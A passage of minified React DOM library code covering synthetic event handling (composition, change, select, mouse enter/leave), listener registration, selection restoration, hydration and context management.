    deltaMode: 0,
  }),
  Xf = Ce(Kf),
  Gf = [9, 13, 27, 32],
  Ws = tt && "CompositionEvent" in window,
  bn = null;
tt && "documentMode" in document && (bn = document.documentMode);
var Jf = tt && "TextEvent" in window && !bn,
  Ou = tt && (!Ws || (bn && 8 < bn && 11 >= bn)),
  Qo = String.fromCharCode(32),
  qo = !1;
function Wu(e, t) {
  switch (e) {
    case "keyup":
      return Gf.indexOf(t.keyCode) !== -1;
    case "keydown":
      return t.keyCode !== 229;
    case "keypress":
    case "mousedown":
    case "focusout":
      return !0;
    default:
      return !1;
  }
}
function bu(e) {
  return ((e = e.detail), typeof e == "object" && "data" in e ? e.data : null);
}
var Xt = !1;
function Zf(e, t) {
  switch (e) {
    case "compositionend":
      return bu(t);
    case "keypress":
      return t.which !== 32 ? null : ((qo = !0), Qo);
    case "textInput":
      return ((e = t.data), e === Qo && qo ? null : e);
    default:
      return null;
  }
}
function eh(e, t) {
  if (Xt)
    return e === "compositionend" || (!Ws && Wu(e, t))
      ? ((e = Du()), (Hr = As = ht = null), (Xt = !1), e)
      : null;
  switch (e) {
    case "paste":
      return null;
    case "keypress":
      if (!(t.ctrlKey || t.altKey || t.metaKey) || (t.ctrlKey && t.altKey)) {
        if (t.char && 1 < t.char.length) return t.char;
        if (t.which) return String.fromCharCode(t.which);
      }
      return null;
    case "compositionend":
      return Ou && t.locale !== "ko" ? null : t.data;
    default:
      return null;
  }
}
var th = {
  color: !0,
  date: !0,
  datetime: !0,
  "datetime-local": !0,
  email: !0,
  month: !0,
  number: !0,
  password: !0,
  range: !0,
  search: !0,
  tel: !0,
  text: !0,
  time: !0,
  url: !0,
  week: !0,
};
function Yo(e) {
  var t = e && e.nodeName && e.nodeName.toLowerCase();
  return t === "input" ? !!th[e.type] : t === "textarea";
}
function Uu(e, t, n, r) {
  (ju(r),
    (t = ul(t, "onChange")),
    0 < t.length &&
      ((n = new Ds("onChange", "change", null, n, r)),
      e.push({ event: n, listeners: t })));
}
var Un = null,
  tr = null;
function nh(e) {
  ec(e, 0);
}
function Ml(e) {
  var t = Zt(e);
  if (hu(t)) return e;
}
function rh(e, t) {
  if (e === "change") return t;
}
var Hu = !1;
if (tt) {
  var ii;
  if (tt) {
    var si = "oninput" in document;
    if (!si) {
      var Ko = document.createElement("div");
      (Ko.setAttribute("oninput", "return;"),
        (si = typeof Ko.oninput == "function"));
    }
    ii = si;
  } else ii = !1;
  Hu = ii && (!document.documentMode || 9 < document.documentMode);
}
function Xo() {
  Un && (Un.detachEvent("onpropertychange", Vu), (tr = Un = null));
}
function Vu(e) {
  if (e.propertyName === "value" && Ml(tr)) {
    var t = [];
    (Uu(t, tr, e, $s(e)), Su(nh, t));
  }
}
function lh(e, t, n) {
  e === "focusin"
    ? (Xo(), (Un = t), (tr = n), Un.attachEvent("onpropertychange", Vu))
    : e === "focusout" && Xo();
}
function ih(e) {
  if (e === "selectionchange" || e === "keyup" || e === "keydown")
    return Ml(tr);
}
function sh(e, t) {
  if (e === "click") return Ml(t);
}
function oh(e, t) {
  if (e === "input" || e === "change") return Ml(t);
}
function ah(e, t) {
  return (e === t && (e !== 0 || 1 / e === 1 / t)) || (e !== e && t !== t);
}
var De = typeof Object.is == "function" ? Object.is : ah;
function nr(e, t) {
  if (De(e, t)) return !0;
  if (typeof e != "object" || e === null || typeof t != "object" || t === null)
    return !1;
  var n = Object.keys(e),
    r = Object.keys(t);
  if (n.length !== r.length) return !1;
  for (r = 0; r < n.length; r++) {
    var i = n[r];
    if (!Li.call(t, i) || !De(e[i], t[i])) return !1;
  }
  return !0;
}
function Go(e) {
  for (; e && e.firstChild; ) e = e.firstChild;
  return e;
}
function Jo(e, t) {
  var n = Go(e);
  e = 0;
  for (var r; n; ) {
    if (n.nodeType === 3) {
      if (((r = e + n.textContent.length), e <= t && r >= t))
        return { node: n, offset: t - e };
      e = r;
    }
    e: {
      for (; n; ) {
        if (n.nextSibling) {
          n = n.nextSibling;
          break e;
        }
        n = n.parentNode;
      }
      n = void 0;
    }
    n = Go(n);
  }
}
function Qu(e, t) {
  return e && t
    ? e === t
      ? !0
      : e && e.nodeType === 3
        ? !1
        : t && t.nodeType === 3
          ? Qu(e, t.parentNode)
          : "contains" in e
            ? e.contains(t)
            : e.compareDocumentPosition
              ? !!(e.compareDocumentPosition(t) & 16)
              : !1
    : !1;
}
function qu() {
  for (var e = window, t = nl(); t instanceof e.HTMLIFrameElement; ) {
    try {
      var n = typeof t.contentWindow.location.href == "string";
    } catch {
      n = !1;
    }
    if (n) e = t.contentWindow;
    else break;
    t = nl(e.document);
  }
  return t;
}
function bs(e) {
  var t = e && e.nodeName && e.nodeName.toLowerCase();
  return (
    t &&
    ((t === "input" &&
      (e.type === "text" ||
        e.type === "search" ||
        e.type === "tel" ||
        e.type === "url" ||
        e.type === "password")) ||
      t === "textarea" ||
      e.contentEditable === "true")
  );
}
function uh(e) {
  var t = qu(),
    n = e.focusedElem,
    r = e.selectionRange;
  if (
    t !== n &&
    n &&
    n.ownerDocument &&
    Qu(n.ownerDocument.documentElement, n)
  ) {
    if (r !== null && bs(n)) {
      if (
        ((t = r.start),
        (e = r.end),
        e === void 0 && (e = t),
        "selectionStart" in n)
      )
        ((n.selectionStart = t),
          (n.selectionEnd = Math.min(e, n.value.length)));
      else if (
        ((e = ((t = n.ownerDocument || document) && t.defaultView) || window),
        e.getSelection)
      ) {
        e = e.getSelection();
        var i = n.textContent.length,
          s = Math.min(r.start, i);
        ((r = r.end === void 0 ? s : Math.min(r.end, i)),
          !e.extend && s > r && ((i = r), (r = s), (s = i)),
          (i = Jo(n, s)));
        var o = Jo(n, r);
        i &&
          o &&
          (e.rangeCount !== 1 ||
            e.anchorNode !== i.node ||
            e.anchorOffset !== i.offset ||
            e.focusNode !== o.node ||
            e.focusOffset !== o.offset) &&
          ((t = t.createRange()),
          t.setStart(i.node, i.offset),
          e.removeAllRanges(),
          s > r
            ? (e.addRange(t), e.extend(o.node, o.offset))
            : (t.setEnd(o.node, o.offset), e.addRange(t)));
      }
    }
    for (t = [], e = n; (e = e.parentNode); )
      e.nodeType === 1 &&
        t.push({ element: e, left: e.scrollLeft, top: e.scrollTop });
    for (typeof n.focus == "function" && n.focus(), n = 0; n < t.length; n++)
      ((e = t[n]),
        (e.element.scrollLeft = e.left),
        (e.element.scrollTop = e.top));
  }
}
var ch = tt && "documentMode" in document && 11 >= document.documentMode,
  Gt = null,
  qi = null,
  Hn = null,
  Yi = !1;
function Zo(e, t, n) {
  var r = n.window === n ? n.document : n.nodeType === 9 ? n : n.ownerDocument;
  Yi ||
    Gt == null ||
    Gt !== nl(r) ||
    ((r = Gt),
    "selectionStart" in r && bs(r)
      ? (r = { start: r.selectionStart, end: r.selectionEnd })
      : ((r = (
          (r.ownerDocument && r.ownerDocument.defaultView) ||
          window
        ).getSelection()),
        (r = {
          anchorNode: r.anchorNode,
          anchorOffset: r.anchorOffset,
          focusNode: r.focusNode,
          focusOffset: r.focusOffset,
        })),
    (Hn && nr(Hn, r)) ||
      ((Hn = r),
      (r = ul(qi, "onSelect")),
      0 < r.length &&
        ((t = new Ds("onSelect", "select", null, t, n)),
        e.push({ event: t, listeners: r }),
        (t.target = Gt))));
}
function Rr(e, t) {
  var n = {};
  return (
    (n[e.toLowerCase()] = t.toLowerCase()),
    (n["Webkit" + e] = "webkit" + t),
    (n["Moz" + e] = "moz" + t),
    n
  );
}
var Jt = {
    animationend: Rr("Animation", "AnimationEnd"),
    animationiteration: Rr("Animation", "AnimationIteration"),
    animationstart: Rr("Animation", "AnimationStart"),
    transitionend: Rr("Transition", "TransitionEnd"),
  },
  oi = {},
  Yu = {};
tt &&
  ((Yu = document.createElement("div").style),
  "AnimationEvent" in window ||
    (delete Jt.animationend.animation,
    delete Jt.animationiteration.animation,
    delete Jt.animationstart.animation),
  "TransitionEvent" in window || delete Jt.transitionend.transition);
function Tl(e) {
  if (oi[e]) return oi[e];
  if (!Jt[e]) return e;
  var t = Jt[e],
    n;
  for (n in t) if (t.hasOwnProperty(n) && n in Yu) return (oi[e] = t[n]);
  return e;
}
var Ku = Tl("animationend"),
  Xu = Tl("animationiteration"),
  Gu = Tl("animationstart"),
  Ju = Tl("transitionend"),
  Zu = new Map(),
  ea =
    "abort auxClick cancel canPlay canPlayThrough click close contextMenu copy cut drag dragEnd dragEnter dragExit dragLeave dragOver dragStart drop durationChange emptied encrypted ended error gotPointerCapture input invalid keyDown keyPress keyUp load loadedData loadedMetadata loadStart lostPointerCapture mouseDown mouseMove mouseOut mouseOver mouseUp paste pause play playing pointerCancel pointerDown pointerMove pointerOut pointerOver pointerUp progress rateChange reset resize seeked seeking stalled submit suspend timeUpdate touchCancel touchEnd touchStart volumeChange scroll toggle touchMove waiting wheel".split(
      " ",
    );
function Ct(e, t) {
  (Zu.set(e, t), Ut(t, [e]));
}
for (var ai = 0; ai < ea.length; ai++) {
  var ui = ea[ai],
    dh = ui.toLowerCase(),
    fh = ui[0].toUpperCase() + ui.slice(1);
  Ct(dh, "on" + fh);
}
Ct(Ku, "onAnimationEnd");
Ct(Xu, "onAnimationIteration");
Ct(Gu, "onAnimationStart");
Ct("dblclick", "onDoubleClick");
Ct("focusin", "onFocus");
Ct("focusout", "onBlur");
Ct(Ju, "onTransitionEnd");
pn("onMouseEnter", ["mouseout", "mouseover"]);
pn("onMouseLeave", ["mouseout", "mouseover"]);
pn("onPointerEnter", ["pointerout", "pointerover"]);
pn("onPointerLeave", ["pointerout", "pointerover"]);
Ut(
  "onChange",
  "change click focusin focusout input keydown keyup selectionchange".split(
    " ",
  ),
);
Ut(
  "onSelect",
  "focusout contextmenu dragend focusin keydown keyup mousedown mouseup selectionchange".split(
    " ",
  ),
);
Ut("onBeforeInput", ["compositionend", "keypress", "textInput", "paste"]);
Ut(
  "onCompositionEnd",
  "compositionend focusout keydown keypress keyup mousedown".split(" "),
);
Ut(
  "onCompositionStart",
  "compositionstart focusout keydown keypress keyup mousedown".split(" "),
);
Ut(
  "onCompositionUpdate",
  "compositionupdate focusout keydown keypress keyup mousedown".split(" "),
);
var Dn =
    "abort canplay canplaythrough durationchange emptied encrypted ended error loadeddata loadedmetadata loadstart pause play playing progress ratechange resize seeked seeking stalled suspend timeupdate volumechange waiting".split(
      " ",
    ),
  hh = new Set("cancel close invalid load scroll toggle".split(" ").concat(Dn));
function ta(e, t, n) {
  var r = e.type || "unknown-event";
  ((e.currentTarget = n), df(r, t, void 0, e), (e.currentTarget = null));
}
function ec(e, t) {
  t = (t & 4) !== 0;
  for (var n = 0; n < e.length; n++) {
    var r = e[n],
      i = r.event;
    r = r.listeners;
    e: {
      var s = void 0;
      if (t)
        for (var o = r.length - 1; 0 <= o; o--) {
          var a = r[o],
            u = a.instance,
            c = a.currentTarget;
          if (((a = a.listener), u !== s && i.isPropagationStopped())) break e;
          (ta(i, a, c), (s = u));
        }
      else
        for (o = 0; o < r.length; o++) {
          if (
            ((a = r[o]),
            (u = a.instance),
            (c = a.currentTarget),
            (a = a.listener),
            u !== s && i.isPropagationStopped())
          )
            break e;
          (ta(i, a, c), (s = u));
        }
    }
  }
  if (ll) throw ((e = Ui), (ll = !1), (Ui = null), e);
}
function O(e, t) {
  var n = t[Zi];
  n === void 0 && (n = t[Zi] = new Set());
  var r = e + "__bubble";
  n.has(r) || (tc(t, e, 2, !1), n.add(r));
}
function ci(e, t, n) {
  var r = 0;
  (t && (r |= 4), tc(n, e, r, t));
}
var Mr = "_reactListening" + Math.random().toString(36).slice(2);
function rr(e) {
  if (!e[Mr]) {
    ((e[Mr] = !0),
      au.forEach(function (n) {
        n !== "selectionchange" && (hh.has(n) || ci(n, !1, e), ci(n, !0, e));
      }));
    var t = e.nodeType === 9 ? e : e.ownerDocument;
    t === null || t[Mr] || ((t[Mr] = !0), ci("selectionchange", !1, t));
  }
}
function tc(e, t, n, r) {
  switch (Au(t)) {
    case 1:
      var i = Ef;
      break;
    case 4:
      i = Lf;
      break;
    default:
      i = Fs;
  }
  ((n = i.bind(null, t, n, e)),
    (i = void 0),
    !bi ||
      (t !== "touchstart" && t !== "touchmove" && t !== "wheel") ||
      (i = !0),
    r
      ? i !== void 0
        ? e.addEventListener(t, n, { capture: !0, passive: i })
        : e.addEventListener(t, n, !0)
      : i !== void 0
        ? e.addEventListener(t, n, { passive: i })
        : e.addEventListener(t, n, !1));
}
function di(e, t, n, r, i) {
  var s = r;
  if (!(t & 1) && !(t & 2) && r !== null)
    e: for (;;) {
      if (r === null) return;
      var o = r.tag;
      if (o === 3 || o === 4) {
        var a = r.stateNode.containerInfo;
        if (a === i || (a.nodeType === 8 && a.parentNode === i)) break;
        if (o === 4)
          for (o = r.return; o !== null; ) {
            var u = o.tag;
            if (
              (u === 3 || u === 4) &&
              ((u = o.stateNode.containerInfo),
              u === i || (u.nodeType === 8 && u.parentNode === i))
            )
              return;
            o = o.return;
          }
        for (; a !== null; ) {
          if (((o = $t(a)), o === null)) return;
          if (((u = o.tag), u === 5 || u === 6)) {
            r = s = o;
            continue e;
          }
          a = a.parentNode;
        }
      }
      r = r.return;
    }
  Su(function () {
    var c = s,
      h = $s(n),
      f = [];
    e: {
      var v = Zu.get(e);
      if (v !== void 0) {
        var y = Ds,
          j = e;
        switch (e) {
          case "keypress":
            if (Vr(n) === 0) break e;
          case "keydown":
          case "keyup":
            y = Uf;
            break;
          case "focusin":
            ((j = "focus"), (y = li));
            break;
          case "focusout":
            ((j = "blur"), (y = li));
            break;
          case "beforeblur":
          case "afterblur":
            y = li;
            break;
          case "click":
            if (n.button === 2) break e;
          case "auxclick":
          case "dblclick":
          case "mousedown":
          case "mousemove":
          case "mouseup":
          case "mouseout":
          case "mouseover":
          case "contextmenu":
            y = Uo;
            break;
          case "drag":
          case "dragend":
          case "dragenter":
          case "dragexit":
          case "dragleave":
          case "dragover":
          case "dragstart":
          case "drop":
            y = Mf;
            break;
          case "touchcancel":
          case "touchend":
          case "touchmove":
          case "touchstart":
            y = Qf;
            break;
          case Ku:
          case Xu:
          case Gu:
            y = If;
            break;
          case Ju:
            y = Yf;
            break;
          case "scroll":
            y = Pf;
            break;
          case "wheel":
            y = Xf;
            break;
          case "copy":
          case "cut":
          case "paste":
            y = zf;
            break;
          case "gotpointercapture":
          case "lostpointercapture":
          case "pointercancel":
          case "pointerdown":
          case "pointermove":
          case "pointerout":
          case "pointerover":
          case "pointerup":
            y = Vo;
        }
        var g = (t & 4) !== 0,
          k = !g && e === "scroll",
          m = g ? (v !== null ? v + "Capture" : null) : v;
        g = [];
        for (var p = c, d; p !== null; ) {
          d = p;
          var w = d.stateNode;
          if (
            (d.tag === 5 &&
              w !== null &&
              ((d = w),
              m !== null && ((w = Gn(p, m)), w != null && g.push(lr(p, w, d)))),
            k)
          )
            break;
          p = p.return;
        }
        0 < g.length &&
          ((v = new y(v, j, null, n, h)), f.push({ event: v, listeners: g }));
      }
    }
    if (!(t & 7)) {
      e: {
        if (
          ((v = e === "mouseover" || e === "pointerover"),
          (y = e === "mouseout" || e === "pointerout"),
          v &&
            n !== Oi &&
            (j = n.relatedTarget || n.fromElement) &&
            ($t(j) || j[nt]))
        )
          break e;
        if (
          (y || v) &&
          ((v =
            h.window === h
              ? h
              : (v = h.ownerDocument)
                ? v.defaultView || v.parentWindow
                : window),
          y
            ? ((j = n.relatedTarget || n.toElement),
              (y = c),
              (j = j ? $t(j) : null),
              j !== null &&
                ((k = Ht(j)), j !== k || (j.tag !== 5 && j.tag !== 6)) &&
                (j = null))
            : ((y = null), (j = c)),
          y !== j)
        ) {
          if (
            ((g = Uo),
            (w = "onMouseLeave"),
            (m = "onMouseEnter"),
            (p = "mouse"),
            (e === "pointerout" || e === "pointerover") &&
              ((g = Vo),
              (w = "onPointerLeave"),
              (m = "onPointerEnter"),
              (p = "pointer")),
            (k = y == null ? v : Zt(y)),
            (d = j == null ? v : Zt(j)),
            (v = new g(w, p + "leave", y, n, h)),
            (v.target = k),
            (v.relatedTarget = d),
            (w = null),
            $t(h) === c &&
              ((g = new g(m, p + "enter", j, n, h)),
              (g.target = d),
              (g.relatedTarget = k),
              (w = g)),
            (k = w),
            y && j)
          )
            t: {
              for (g = y, m = j, p = 0, d = g; d; d = Vt(d)) p++;
              for (d = 0, w = m; w; w = Vt(w)) d++;
              for (; 0 < p - d; ) ((g = Vt(g)), p--);
              for (; 0 < d - p; ) ((m = Vt(m)), d--);
              for (; p--; ) {
                if (g === m || (m !== null && g === m.alternate)) break t;
                ((g = Vt(g)), (m = Vt(m)));
              }
              g = null;
            }
          else g = null;
          (y !== null && na(f, v, y, g, !1),
            j !== null && k !== null && na(f, k, j, g, !0));
        }
      }
      e: {
        if (
          ((v = c ? Zt(c) : window),
          (y = v.nodeName && v.nodeName.toLowerCase()),
          y === "select" || (y === "input" && v.type === "file"))
        )
          var N = rh;
        else if (Yo(v))
          if (Hu) N = oh;
          else {
            N = ih;
            var C = lh;
          }
        else
          (y = v.nodeName) &&
            y.toLowerCase() === "input" &&
            (v.type === "checkbox" || v.type === "radio") &&
            (N = sh);
        if (N && (N = N(e, c))) {
          Uu(f, N, n, h);
          break e;
        }
        (C && C(e, v, c),
          e === "focusout" &&
            (C = v._wrapperState) &&
            C.controlled &&
            v.type === "number" &&
            Bi(v, "number", v.value));
      }
      switch (((C = c ? Zt(c) : window), e)) {
        case "focusin":
          (Yo(C) || C.contentEditable === "true") &&
            ((Gt = C), (qi = c), (Hn = null));
          break;
        case "focusout":
          Hn = qi = Gt = null;
          break;
        case "mousedown":
          Yi = !0;
          break;
        case "contextmenu":
        case "mouseup":
        case "dragend":
          ((Yi = !1), Zo(f, n, h));
          break;
        case "selectionchange":
          if (ch) break;
        case "keydown":
        case "keyup":
          Zo(f, n, h);
      }
      var _;
      if (Ws)
        e: {
          switch (e) {
            case "compositionstart":
              var L = "onCompositionStart";
              break e;
            case "compositionend":
              L = "onCompositionEnd";
              break e;
            case "compositionupdate":
              L = "onCompositionUpdate";
              break e;
          }
          L = void 0;
        }
      else
        Xt
          ? Wu(e, n) && (L = "onCompositionEnd")
          : e === "keydown" && n.keyCode === 229 && (L = "onCompositionStart");
      (L &&
        (Ou &&
          n.locale !== "ko" &&
          (Xt || L !== "onCompositionStart"
            ? L === "onCompositionEnd" && Xt && (_ = Du())
            : ((ht = h),
              (As = "value" in ht ? ht.value : ht.textContent),
              (Xt = !0))),
        (C = ul(c, L)),
        0 < C.length &&
          ((L = new Ho(L, e, null, n, h)),
          f.push({ event: L, listeners: C }),
          _ ? (L.data = _) : ((_ = bu(n)), _ !== null && (L.data = _)))),
        (_ = Jf ? Zf(e, n) : eh(e, n)) &&
          ((c = ul(c, "onBeforeInput")),
          0 < c.length &&
            ((h = new Ho("onBeforeInput", "beforeinput", null, n, h)),
            f.push({ event: h, listeners: c }),
            (h.data = _))));
    }
    ec(f, t);
  });
}
function lr(e, t, n) {
  return { instance: e, listener: t, currentTarget: n };
}
function ul(e, t) {
  for (var n = t + "Capture", r = []; e !== null; ) {
    var i = e,
      s = i.stateNode;
    (i.tag === 5 &&
      s !== null &&
      ((i = s),
      (s = Gn(e, n)),
      s != null && r.unshift(lr(e, s, i)),
      (s = Gn(e, t)),
      s != null && r.push(lr(e, s, i))),
      (e = e.return));
  }
  return r;
}
function Vt(e) {
  if (e === null) return null;
  do e = e.return;
  while (e && e.tag !== 5);
  return e || null;
}
function na(e, t, n, r, i) {
  for (var s = t._reactName, o = []; n !== null && n !== r; ) {
    var a = n,
      u = a.alternate,
      c = a.stateNode;
    if (u !== null && u === r) break;
    (a.tag === 5 &&
      c !== null &&
      ((a = c),
      i
        ? ((u = Gn(n, s)), u != null && o.unshift(lr(n, u, a)))
        : i || ((u = Gn(n, s)), u != null && o.push(lr(n, u, a)))),
      (n = n.return));
  }
  o.length !== 0 && e.push({ event: t, listeners: o });
}
var ph = /\r\n?/g,
  mh = /\u0000|\uFFFD/g;
function ra(e) {
  return (typeof e == "string" ? e : "" + e)
    .replace(
      ph,
      `
`,
    )
    .replace(mh, "");
}
function Tr(e, t, n) {
  if (((t = ra(t)), ra(e) !== t && n)) throw Error(S(425));
}
function cl() {}
var Ki = null,
  Xi = null;
function Gi(e, t) {
  return (
    e === "textarea" ||
    e === "noscript" ||
    typeof t.children == "string" ||
    typeof t.children == "number" ||
    (typeof t.dangerouslySetInnerHTML == "object" &&
      t.dangerouslySetInnerHTML !== null &&
      t.dangerouslySetInnerHTML.__html != null)
  );
}
var Ji = typeof setTimeout == "function" ? setTimeout : void 0,
  vh = typeof clearTimeout == "function" ? clearTimeout : void 0,
  la = typeof Promise == "function" ? Promise : void 0,
  xh =
    typeof queueMicrotask == "function"
      ? queueMicrotask
      : typeof la < "u"
        ? function (e) {
            return la.resolve(null).then(e).catch(gh);
          }
        : Ji;
function gh(e) {
  setTimeout(function () {
    throw e;
  });
}
function fi(e, t) {
  var n = t,
    r = 0;
  do {
    var i = n.nextSibling;
    if ((e.removeChild(n), i && i.nodeType === 8))
      if (((n = i.data), n === "/$")) {
        if (r === 0) {
          (e.removeChild(i), er(t));
          return;
        }
        r--;
      } else (n !== "$" && n !== "$?" && n !== "$!") || r++;
    n = i;
  } while (n);
  er(t);
}
function gt(e) {
  for (; e != null; e = e.nextSibling) {
    var t = e.nodeType;
    if (t === 1 || t === 3) break;
    if (t === 8) {
      if (((t = e.data), t === "$" || t === "$!" || t === "$?")) break;
      if (t === "/$") return null;
    }
  }
  return e;
}
function ia(e) {
  e = e.previousSibling;
  for (var t = 0; e; ) {
    if (e.nodeType === 8) {
      var n = e.data;
      if (n === "$" || n === "$!" || n === "$?") {
        if (t === 0) return e;
        t--;
      } else n === "/$" && t++;
    }
    e = e.previousSibling;
  }
  return null;
}
var Nn = Math.random().toString(36).slice(2),
  He = "__reactFiber$" + Nn,
  ir = "__reactProps$" + Nn,
  nt = "__reactContainer$" + Nn,
  Zi = "__reactEvents$" + Nn,
  yh = "__reactListeners$" + Nn,
  jh = "__reactHandles$" + Nn;
function $t(e) {
  var t = e[He];
  if (t) return t;
  for (var n = e.parentNode; n; ) {
    if ((t = n[nt] || n[He])) {
      if (
        ((n = t.alternate),
        t.child !== null || (n !== null && n.child !== null))
      )
        for (e = ia(e); e !== null; ) {
          if ((n = e[He])) return n;
          e = ia(e);
        }
      return t;
    }
    ((e = n), (n = e.parentNode));
  }
  return null;
}
function vr(e) {
  return (
    (e = e[He] || e[nt]),
    !e || (e.tag !== 5 && e.tag !== 6 && e.tag !== 13 && e.tag !== 3) ? null : e
  );
}
function Zt(e) {
  if (e.tag === 5 || e.tag === 6) return e.stateNode;
  throw Error(S(33));
}
function $l(e) {
  return e[ir] || null;
}
var es = [],
  en = -1;
function _t(e) {
  return { current: e };
}
function W(e) {
  0 > en || ((e.current = es[en]), (es[en] = null), en--);
}
function A(e, t) {
  (en++, (es[en] = e.current), (e.current = t));
}
var St = {},
  ce = _t(St),
  xe = _t(!1),
  At = St;
function mn(e, t) {
  var n = e.type.contextTypes;
  if (!n) return St;
  var r = e.stateNode;
  if (r && r.__reactInternalMemoizedUnmaskedChildContext === t)
    return r.__reactInternalMemoizedMaskedChildContext;
  var i = {},
    s;
  for (s in n) i[s] = t[s];
  return (
    r &&
      ((e = e.stateNode),
      (e.__reactInternalMemoizedUnmaskedChildContext = t),
      (e.__reactInternalMemoizedMaskedChildContext = i)),
    i
  );
}
function ge(e) {
  return ((e = e.childContextTypes), e != null);
}
function dl() {
  (W(xe), W(ce));
}
function sa(e, t, n) {
  if (ce.current !== St) throw Error(S(168));
  (A(ce, t), A(xe, n));
}
function nc(e, t, n) {
  var r = e.stateNode;
  if (((t = t.childContextTypes), typeof r.getChildContext != "function"))
    return n;
  r = r.getChildContext();
  for (var i in r) if (!(i in t)) throw Error(S(108, rf(e) || "Unknown", i));
  return Q({}, n, r);
}
function fl(e) {
  return (
    (e =
      ((e = e.stateNode) && e.__reactInternalMemoizedMergedChildContext) || St),
    (At = ce.current),
    A(ce, e),
    A(xe, xe.current),
    !0
  );
}
function oa(e, t, n) {
  var r = e.stateNode;
  if (!r) throw Error(S(169));
  (n
    ? ((e = nc(e, t, At)),
      (r.__reactInternalMemoizedMergedChildContext = e),
      W(xe),
      W(ce),
      A(ce, e))
    : W(xe),
    A(xe, n));
}
var Ge = null,
  Il = !1,
  hi = !1;
function rc(e) {
  Ge === null ? (Ge = [e]) : Ge.push(e);
}
function wh(e) {
  ((Il = !0), rc(e));
}
function Et() {
  if (!hi && Ge !== null) {
    hi = !0;
    var e = 0,
      t = F;
    try {
      var n = Ge;
      for (F = 1; e < n.length; e++) {
        var r = n[e];
        do r = r(!0);
        while (r !== null);
      }
      ((Ge = null), (Il = !1));
    } catch (i) {
      throw (Ge !== null && (Ge = Ge.slice(e + 1)), Lu(Is, Et), i);
    } finally {
      ((F = t), (hi = !1));
    }
  }
  return null;
}
var tn = [],
  nn = 0,
  hl = null,
  pl = 0,
  Ee = [],
  Le = 0,
  Dt = null,
  Je = 1,
  Ze = "";
function Mt(e, t) {
  ((tn[nn++] = pl), (tn[nn++] = hl), (hl = e), (pl = t));
}
function lc(e, t, n) {
  ((Ee[Le++] = Je), (Ee[Le++] = Ze), (Ee[Le++] = Dt), (Dt = e));
  var r = Je;
  e = Ze;
  var i = 32 - Fe(r) - 1;
  ((r &= ~(1 << i)), (n += 1));
  var s = 32 - Fe(t) + i;
  if (30 < s) {
    var o = i - (i % 5);
    ((s = (r & ((1 << o) - 1)).toString(32)),
      (r >>= o),
      (i -= o),
      (Je = (1 << (32 - Fe(t) + i)) | (n << i) | r),
      (Ze = s + e));
  } else ((Je = (1 << s) | (n << i) | r), (Ze = e));
}
function Us(e) {
  e.return !== null && (Mt(e, 1), lc(e, 1, 0));
}
function Hs(e) {
  for (; e === hl; )
    ((hl = tn[--nn]), (tn[nn] = null), (pl = tn[--nn]), (tn[nn] = null));
  for (; e === Dt; )
    ((Dt = Ee[--Le]),
      (Ee[Le] = null),
      (Ze = Ee[--Le]),
      (Ee[Le] = null),
      (Je = Ee[--Le]),
      (Ee[Le] = null));
}
var ke = null,
  we = null,
  b = !1,
  ze = null;
function ic(e, t) {
  var n = Pe(5, null, null, 0);
  ((n.elementType = "DELETED"),
    (n.stateNode = t),
    (n.return = e),
    (t = e.deletions),
    t === null ? ((e.deletions = [n]), (e.flags |= 16)) : t.push(n));
}
function aa(e, t) {
  switch (e.tag) {
    case 5:
      var n = e.type;
      return (
        (t =
          t.nodeType !== 1 || n.toLowerCase() !== t.nodeName.toLowerCase()
            ? null
            : t),
        t !== null
          ? ((e.stateNode = t), (ke = e), (we = gt(t.firstChild)), !0)
          : !1
      );
    case 6:
      return (
        (t = e.pendingProps === "" || t.nodeType !== 3 ? null : t),
        t !== null ? ((e.stateNode = t), (ke = e), (we = null), !0) : !1
      );
    case 13:
      return (
        (t = t.nodeType !== 8 ? null : t),
        t !== null
          ? ((n = Dt !== null ? { id: Je, overflow: Ze } : null),
            (e.memoizedState = {
              dehydrated: t,
              treeContext: n,
              retryLane: 1073741824,
            }),
            (n = Pe(18, null, null, 0)),
            (n.stateNode = t),
            (n.return = e),
            (e.child = n),
            (ke = e),
            (we = null),
            !0)
          : !1
      );
    default:
      return !1;
  }
}
function ts(e) {
  return (e.mode & 1) !== 0 && (e.flags & 128) === 0;
}
function ns(e) {
  if (b) {
    var t = we;
    if (t) {
      var n = t;
      if (!aa(e, t)) {
        if (ts(e)) throw Error(S(418));
        t = gt(n.nextSibling);
        var r = ke;
        t && aa(e, t)
          ? ic(r, n)
          : ((e.flags = (e.flags & -4097) | 2), (b = !1), (ke = e));
      }
    } else {
      if (ts(e)) throw Error(S(418));
      ((e.flags = (e.flags & -4097) | 2), (b = !1), (ke = e));
    }
  }
}
function ua(e) {
  for (e = e.return; e !== null && e.tag !== 5 && e.tag !== 3 && e.tag !== 13; )
    e = e.return;
  ke = e;
}
function $r(e) {
  if (e !== ke) return !1;
  if (!b) return (ua(e), (b = !0), !1);
  var t;
  if (
    ((t = e.tag !== 3) &&
      !(t = e.tag !== 5) &&
      ((t = e.type),
      (t = t !== "head" && t !== "body" && !Gi(e.type, e.memoizedProps))),
    t && (t = we))
  ) {
    if (ts(e)) throw (sc(), Error(S(418)));
    for (; t; ) (ic(e, t), (t = gt(t.nextSibling)));
  }
  if ((ua(e), e.tag === 13)) {
    if (((e = e.memoizedState), (e = e !== null ? e.dehydrated : null), !e))
      throw Error(S(317));
    e: {
      for (e = e.nextSibling, t = 0; e; ) {
        if (e.nodeType === 8) {
          var n = e.data;
          if (n === "/$") {
            if (t === 0) {
              we = gt(e.nextSibling);
              break e;
            }
            t--;
          } else (n !== "$" && n !== "$!" && n !== "$?") || t++;
        }
        e = e.nextSibling;
      }
      we = null;
    }
  } else we = ke ? gt(e.stateNode.nextSibling) : null;
  return !0;
}
function sc() {
  for (var e = we; e; ) e = gt(e.nextSibling);
}
function vn() {
  ((we = ke = null), (b = !1));
}
function Vs(e) {
  ze === null ? (ze = [e]) : ze.push(e);
}
var kh = st.ReactCurrentBatchConfig;
function Tn(e, t, n) {
  if (
    ((e = n.ref), e !== null && typeof e != "function" && typeof e != "object")
  ) {
    if (n._owner) {
      if (((n = n._owner), n)) {
        if (n.tag !== 1) throw Error(S(309));
        var r = n.stateNode;
      }
      if (!r) throw Error(S(147, e));
      var i = r,
        s = "" + e;
      return t !== null &&
        t.ref !== null &&
        typeof t.ref == "function" &&
        t.ref._stringRef === s
        ? t.ref
        : ((t = function (o) {
            var a = i.refs;
            o === null ? delete a[s] : (a[s] = o);
          }),
          (t._stringRef = s),
          t);
    }
    if (typeof e != "string") throw Error(S(284));
    if (!n._owner) throw Error(S(290, e));
  }
  return e;
}
